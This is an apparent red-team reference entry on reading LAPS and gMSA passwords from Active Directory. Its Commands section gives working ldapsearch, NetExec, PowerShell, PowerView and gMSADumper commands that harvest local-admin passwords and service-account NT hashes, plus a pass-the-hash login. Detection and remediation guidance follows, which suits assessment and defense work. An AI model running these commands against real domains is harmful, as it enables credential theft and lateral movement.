---
id: CA-LAPS-GMSA-READ
title: "LAPS & gMSA Password Read from Active Directory"
category: credential-access
attack: ["T1555"]
platforms: ["ad", "windows"]
tags: ["laps", "gmsa", "ldap", "dacl-abuse", "netexec"]
tools: ["netexec", "ldapsearch", "gMSADumper", "PowerView"]
risk: low
---
# LAPS & gMSA Password Read from Active Directory

> **ATT&CK:** T1555 · **Category:** Credential Access · **Platforms:** ad, windows · **OPSEC risk:** low

## Overview

Active Directory itself acts as a password store: LAPS keeps the local administrator password of each machine in the ms-Mcs-AdmPwd (legacy) or msLAPS-Password (Windows LAPS) attribute, and group Managed Service Accounts keep an auto-rotated password blob in msDS-ManagedPassword. Any principal delegated the read right over those attributes can simply query them via LDAP, with no code execution on the target. This turns an over-permissive ACL into instant local-admin or service-account credentials, often a fast path to lateral movement or tier-0.

## Commands

```bash
# Read legacy LAPS cleartext passwords for every computer object you are delegated to see.
ldapsearch -x -H ldap://<DC_IP> -D "<USER>@<DOMAIN>" -w '<PASSWORD>' -b "DC=<DC>,DC=<TLD>" "(ms-Mcs-AdmPwd=*)" ms-Mcs-AdmPwd ms-Mcs-AdmPwdExpirationTime
# NetExec LAPS module: resolve and decrypt both legacy and Windows LAPS passwords.
nxc ldap <DC_IP> -u <USER> -p <PASSWORD> -M laps
# Windows LAPS via the RSAT PowerShell module, including the encrypted-password path.
Get-LapsADPassword -Identity <COMPUTER> -AsPlainText
# PowerView: enumerate which principals are delegated to read a host's LAPS password (hunt the ACL).
Get-DomainObjectAcl -ResolveGUIDs -Identity <COMPUTER> | ? { $_.ObjectAceType -match 'ms-Mcs-AdmPwd' }
# Dump readable gMSA managed-password blobs and derive their NT hashes.
python3 gMSADumper.py -u <USER> -p <PASSWORD> -d <DOMAIN>
# NetExec retrieves gMSA passwords over a sealed LDAP channel.
nxc ldap <DC_IP> -u <USER> -p <PASSWORD> --gmsa
# Reuse the recovered gMSA NT hash with pass-the-hash against the service host.
nxc smb <TARGET> -u '<GMSA_ACCOUNT$>' -H <NTHASH>
```

## Detection & OPSEC

LDAP reads of ms-Mcs-AdmPwd/msLAPS-Password and msDS-ManagedPassword are ordinary directory queries and therefore very quiet unless SACL auditing is enabled on those attributes, in which case Directory Service object-access 4662 on the DC records the read. gMSA managed passwords are returned only over a sealed/encrypted LDAP channel (LDAPS or sign-and-seal), which network baselining can key on. Bulk reads across many computer objects, or one account reading many LAPS passwords in a short window, are strong anomalies; honey computer objects with a read-SACL make excellent tripwires.

## Remediation

Tightly scope the read permissions: grant LAPS All-Extended-Rights/ReadProperty only to tier-appropriate groups, and list only required principals in each gMSA's PrincipalsAllowedToRetrieveManagedPassword. Migrate to Windows LAPS with encrypted passwords and short rotation, and enable SACL auditing (4662) with alerting on ms-Mcs-AdmPwd/msLAPS-Password/msDS-ManagedPassword. Regularly review delegated ACEs (BloodHound ReadLAPSPassword / ReadGMSAPassword edges), deploy honey LAPS objects, and administer via Privileged Access Workstations.

## References

- https://attack.mitre.org/techniques/T1555/
- https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview
- https://github.com/micahvandeusen/gMSADumper

